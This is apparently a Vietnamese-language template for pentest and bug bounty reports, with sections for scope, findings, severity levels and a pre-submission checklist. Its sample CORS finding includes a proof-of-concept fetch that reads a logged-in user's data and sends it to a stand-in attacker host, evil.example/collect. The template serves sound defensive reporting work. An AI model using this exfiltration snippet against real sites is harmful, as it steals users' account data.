# 09 — Mẫu báo cáo pentest / bug bounty

Dùng sau mỗi lần `web-probe` / `ultra-probe` / recon để ghi lại bằng chứng và khuyến nghị.

## 1. Metadata

```markdown
# Penetration Test Report — <target>

| | |
|---|---|
| Client / Owner | <tên> |
| Target | <domain / IP / app> |
| Scope | <in-scope list> (out-of-scope: <...>) |
| Window | <bắt đầu> → <kết thúc> (UTC+7) |
| Tester | <tên> |
| Version | 1.0 |
| Classification | Confidential |
```

## 2. Executive summary

- 2–4 câu: mục tiêu, số finding theo mức độ, rủi ro lớn nhất, khuyến nghị ưu tiên.
- Bảng tổng hợp:

| Severity | Số lượng | Finding chính |
|---|---|---|
| Critical | 0 | — |
| High | 1 | CORS echo + credentials |
| Medium | 2 | Package.json lộ, API docs lộ |
| Low | 3 | Thiếu header, cookie flags, version cũ |
| Info | 4 | robots.txt, security.txt, endpoints |

## 3. Scope & method

- Scope xác nhận bằng văn bản; rate limit đã dùng (ví dụ 30 req/s, delay 300 ms).
- Công cụ: `web-probe --active`, `ultra-probe`, `tool-router`, `nuclei`, `ffuf`, trình duyệt + DevTools.
- Tuân thủ: không sửa/xoá dữ liệu, không gây DoS; dừng ngay khi chứng minh được impact.

## 4. Findings

### 4.1 Bảng tổng hợp

| ID | Severity | Title | Endpoint | Trạng thái |
|---|---|---|---|---|
| F-01 | High | CORS echo origin + credentials | `/api/me` | Open |
| F-02 | Medium | Lộ `package.json` | `/package.json` | Open |

### 4.2 Mẫu chi tiết finding

```markdown
### F-01 — <Title>  [High]

**Affected:** `GET https://target/api/me`
**CWE / OWASP:** CWE-942 / A05:2021 Security Misconfiguration

**Description**
Mô tả ngắn gọn cơ chế lỗi (1–3 câu), không lan man.

**Reproduction**
1. Gửi request:
   ```http
   GET /api/me HTTP/1.1
   Host: target
   Origin: https://evil.example
   ```
2. Quan sát response: `Access-Control-Allow-Origin: https://evil.example`, `Access-Control-Allow-Credentials: true`.
3. PoC JS:
   ```js
   fetch('https://target/api/me', { credentials: 'include' })
     .then(r => r.text())
     .then(data => navigator.sendBeacon('https://evil.example/collect', data))
   ```

**Evidence**
- Raw response headers (dán 5–10 dòng).
- Screenshot / HAR / log `web-probe`.
- Timestamp + request count.

**Impact**
Kẻ tấn công điều khiển được domain bất kỳ có thể đọc dữ liệu user đã đăng nhập → chiếm tài khoản.

**Remediation**
- Whitelist origin chính xác (không echo `Origin`).
- Không set `Access-Control-Allow-Credentials: true` cho `*`.
- Xác thực lại token có ràng buộc origin.

**References**
- OWASP WSTG: <link>
- PayloadsAllTheThings: CORS Misconfiguration
```

## 5. Severity definitions

| Mức | Tiêu chí nhanh |
|---|---|
| Critical | Chiếm quyền admin / đọc toàn bộ dữ liệu / RCE không cần tương tác |
| High | Đọc dữ liệu user khác / auth bypass / upload webshell |
| Medium | Info leak có giá trị (source map, package.json, API docs), stored XSS hạn chế |
| Low | Thiếu security header, version cũ, cookie thiếu flag |
| Info | Quan sát bình thường (robots.txt, security.txt, headers sạch) |

## 6. Phụ lục

- **A. Raw `web-probe` JSON** (`web-report.json`).
- **B. Command log** (lệnh đã chạy + thời gian + rate).
- **C. Cleanup / rollback**: những gì đã ghi vào hệ thống (ví dụ 1 test order chờ `#SVPROBE2612` đã tạo khi test live) và cách dọn.
- **D. Khuyến nghị tổng quát** cho vibe-coded app: ẩn source map/API docs, xoá secret khỏi bundle, bật RLS/server-side auth, kiểm tra webhook signature.

## 7. Checklist trước khi gửi

- [ ] Mọi finding có reproduction tối thiểu, không có bước lan man.
- [ ] Không có secret thật trong báo cáo (che 20 ký tự cuối).
- [ ] Đã phân mức theo bảng trên; có 1 câu impact thực tế.
- [ ] Không có claim chưa test; nếu chưa test ghi rõ "Not verified".
- [ ] Đã ghi scope + thời gian + rate limit.
- [ ] Có rollback/cleanup (nếu đã chạm state).
